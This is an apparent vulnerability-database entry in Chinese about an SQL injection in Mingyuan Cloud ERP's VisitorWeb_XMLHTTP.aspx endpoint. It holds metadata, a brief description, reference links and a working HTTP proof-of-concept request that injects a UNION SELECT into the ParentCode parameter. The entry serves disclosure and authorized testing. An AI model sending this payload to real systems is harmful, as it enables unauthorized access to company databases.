---
title: 明源云ERP VisitorWeb_XMLHTTP.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 明源云
product: 明源云ERP
published: '2023-08-19'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/0f6e6782-ebb4-4352-945c-b2b3caba4329
biupoc_url: https://poc.biu.life/ti/J2_umhFX9gl322iLXJPJlvtNdmkWFBir3_mSxtB8Vo4G8JrDlhRD4x9Gdd6H3f6toKkjbWys2Rkz9BNGums-mabojt7mUpnHA3eNcGfutA
references:
- https://github.com/plbplbp/loudong001/blob/main/%E6%98%8E%E6%BA%90%E4%BA%91/%E6%98%8E%E6%BA%90%E4%BA%91ERP%E6%8E%A5%E5%8F%A3VisitorWeb_XMLHTTP.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.yingjikeji.cn/sys-nd/668.html
- https://www.ddpoc.com/poc/DVB-2023-4937.html
- https://cn-sec.com/archives/1960112.html
- https://www.cnblogs.com/0day-li/p/19007085
- https://github.com/ibaiw/2023Hvv/blob/main/%E6%98%8E%E6%BA%90ERP%E5%AD%98%E5%9C%A8SQL%E6%97%B6%E9%97%B4%E7%9B%B2%E6%B3%A8.md
- https://stack.chaitin.com/techblog/detail/180
- https://cn-sec.com/archives/2662871.html
---

# 明源云ERP VisitorWeb_XMLHTTP.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/J2_umhFX9gl322iLXJPJlvtNdmkWFBir3_mSxtB8Vo4G8JrDlhRD4x9Gdd6H3f6toKkjbWys2Rkz9BNGums-mabojt7mUpnHA3eNcGfutA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：明源云ERP
- **收录日期**：2023-08-19
- **PoC 状态**：Public

## 描述

明源云ERP是一款由明源云科技有限公司开发的企业管理软件。明源云ERP产品旨在帮助企业实现数字化、智能化的管理，提高企业运营效率和核心竞争力。其中 VisitorWeb_XMLHTTP.aspx 路径存在SQL注入漏洞。

## PoC

```http
GET /CgZtbWeb/VisitorWeb/VisitorWeb_XMLHTTP.aspx?ywtype=GetParentProjectName&ParentCode=1'+union+select+sum(3233*3323)--+z HTTP/1.1
Host:
```

独立文件：[`pocs/2023/2023_明源云erp-visitorweb-xmlhttp-aspx-sql注入漏洞.http`](../../pocs/2023/2023_明源云erp-visitorweb-xmlhttp-aspx-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/0f6e6782-ebb4-4352-945c-b2b3caba4329
- https://github.com/plbplbp/loudong001/blob/main/%E6%98%8E%E6%BA%90%E4%BA%91/%E6%98%8E%E6%BA%90%E4%BA%91ERP%E6%8E%A5%E5%8F%A3VisitorWeb_XMLHTTP.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.yingjikeji.cn/sys-nd/668.html
- https://www.ddpoc.com/poc/DVB-2023-4937.html
- https://cn-sec.com/archives/1960112.html
- https://www.cnblogs.com/0day-li/p/19007085
- https://github.com/ibaiw/2023Hvv/blob/main/%E6%98%8E%E6%BA%90ERP%E5%AD%98%E5%9C%A8SQL%E6%97%B6%E9%97%B4%E7%9B%B2%E6%B3%A8.md
- https://stack.chaitin.com/techblog/detail/180
- https://cn-sec.com/archives/2662871.html
